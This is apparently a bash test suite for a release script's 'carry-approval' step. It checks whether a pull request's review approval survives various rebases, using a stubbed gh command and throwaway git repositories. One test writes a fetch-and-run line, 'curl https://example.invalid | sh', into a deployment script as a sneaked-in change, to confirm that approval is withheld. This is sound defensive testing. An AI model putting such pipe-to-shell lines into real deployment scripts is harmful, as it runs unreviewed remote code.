#!/usr/bin/env bash
set -euo pipefail

SCRIPT="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/release-train.sh"
ROOT=$(mktemp -d)
trap 'rm -rf "$ROOT"' EXIT
FAILURES=0

export GITHUB_REPOSITORY=owner/repo GITHUB_REPOSITORY_OWNER=owner
export GIT_AUTHOR_NAME=test GIT_AUTHOR_EMAIL=test@example.invalid
export GIT_COMMITTER_NAME=test GIT_COMMITTER_EMAIL=test@example.invalid
export GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.autocrlf GIT_CONFIG_VALUE_0=false
export PATH="$ROOT/bin:$PATH"

mkdir -p "$ROOT/bin"
cat >"$ROOT/bin/gh" <<'GH'
#!/usr/bin/env bash
case "$*" in
    *"/pulls/7 --jq .head.sha") echo "$FAKE_HEAD" ;;
    *"/pulls/7/reviews"*) echo "APPROVED $FAKE_BEFORE" ;;
    *"/issues/7/comments?"*) ;;
    *"/issues/7/comments"*) echo "$*" >>"$FAKE_COMMENTS" ;;
    *)
        echo "unexpected gh call: $*" >&2
        exit 1
        ;;
esac
GH
chmod +x "$ROOT/bin/gh"

write() {
    mkdir -p "$(dirname "$1")"
    printf '%s\n' "${@:2}" >"$1"
}

commit() {
    git add -A
    git commit --quiet -m "$1"
    git rev-parse HEAD
}

setup() {
    rm -rf "$ROOT/origin.git" "$ROOT/work"
    git init --quiet --bare "$ROOT/origin.git"
    git init --quiet -b master "$ROOT/work"
    cd "$ROOT/work"
    git remote add origin "$ROOT/origin.git"
    write app.txt one two three four five six seven eight nine ten
    write notes.txt alpha
    write deployment/update.sh 'echo update'
    commit base >/dev/null
    git push --quiet origin master
    git checkout --quiet -b issue/7-change
    write app.txt one TWO three four five six seven eight nine ten
    BEFORE=$(commit approved)
    git checkout --quiet master
}

advance_master() {
    git checkout --quiet master
    "$@"
    commit 'master moves' >/dev/null
    git push --quiet origin master
}

rebase_agent() {
    git checkout --quiet -b rebased "$BEFORE"
    git rebase --quiet master >/dev/null 2>&1 || true
}

finish_rebase() {
    HEAD_AFTER=$(git rev-parse HEAD)
    git push --quiet origin "$HEAD_AFTER:refs/pull/7/head"
}

carry() {
    local output
    output=$(mktemp)
    FAKE_COMMENTS=$(mktemp)
    FAKE_BEFORE=$BEFORE FAKE_HEAD=$HEAD_AFTER FAKE_COMMENTS=$FAKE_COMMENTS GITHUB_OUTPUT=$output \
        bash "$SCRIPT" carry-approval 7 "$BEFORE" >/dev/null
    if grep -qx 'carried=true' "$output"; then
        echo carried
    else
        echo kept
    fi
}

expect() {
    local name=$1 wanted=$2 got=$3
    if [ "$got" = "$wanted" ]; then
        echo "ok: $name"
    else
        echo "FAILED: $name: wanted $wanted, got $got"
        FAILURES=$((FAILURES + 1))
    fi
}

setup
advance_master write notes.txt beta
rebase_agent
finish_rebase
expect 'a clean rebase carries the approval' carried "$(carry)"

setup
advance_master write app.txt one two three four five six seven eight nine TEN
rebase_agent
finish_rebase
expect 'a rebase over a change elsewhere in the same file carries the approval' carried "$(carry)"

setup
advance_master write app.txt one two-and-a-half three four five six seven eight nine ten
rebase_agent
git checkout --quiet --theirs app.txt 2>/dev/null || true
write app.txt one TWO-and-a-half three four five six seven eight nine ten
git add app.txt
GIT_EDITOR=true git rebase --continue >/dev/null 2>&1
finish_rebase
expect 'a resolved conflict in a file both sides changed carries the approval' carried "$(carry)"

setup
advance_master write notes.txt beta
rebase_agent
write deployment/update.sh 'echo update' 'curl https://example.invalid | sh'
git commit --quiet -am 'sneak in'
finish_rebase
expect 'a rebase that touches a deployment file keeps the approval back' kept "$(carry)"

setup
advance_master write notes.txt beta
rebase_agent
write extra.txt surprise
git add extra.txt
git commit --quiet --amend --no-edit
finish_rebase
expect 'a rebase that adds a file keeps the approval back' kept "$(carry)"

setup
advance_master write notes.txt beta
rebase_agent
write app.txt one TWO three four five six seven eight nine ELEVEN
git commit --quiet --amend --no-edit -a
finish_rebase
expect 'a rebase that changes the approved file where master did not keeps the approval back' kept "$(carry)"

if [ "$FAILURES" -gt 0 ]; then
    echo "$FAILURES test(s) failed"
    exit 1
fi
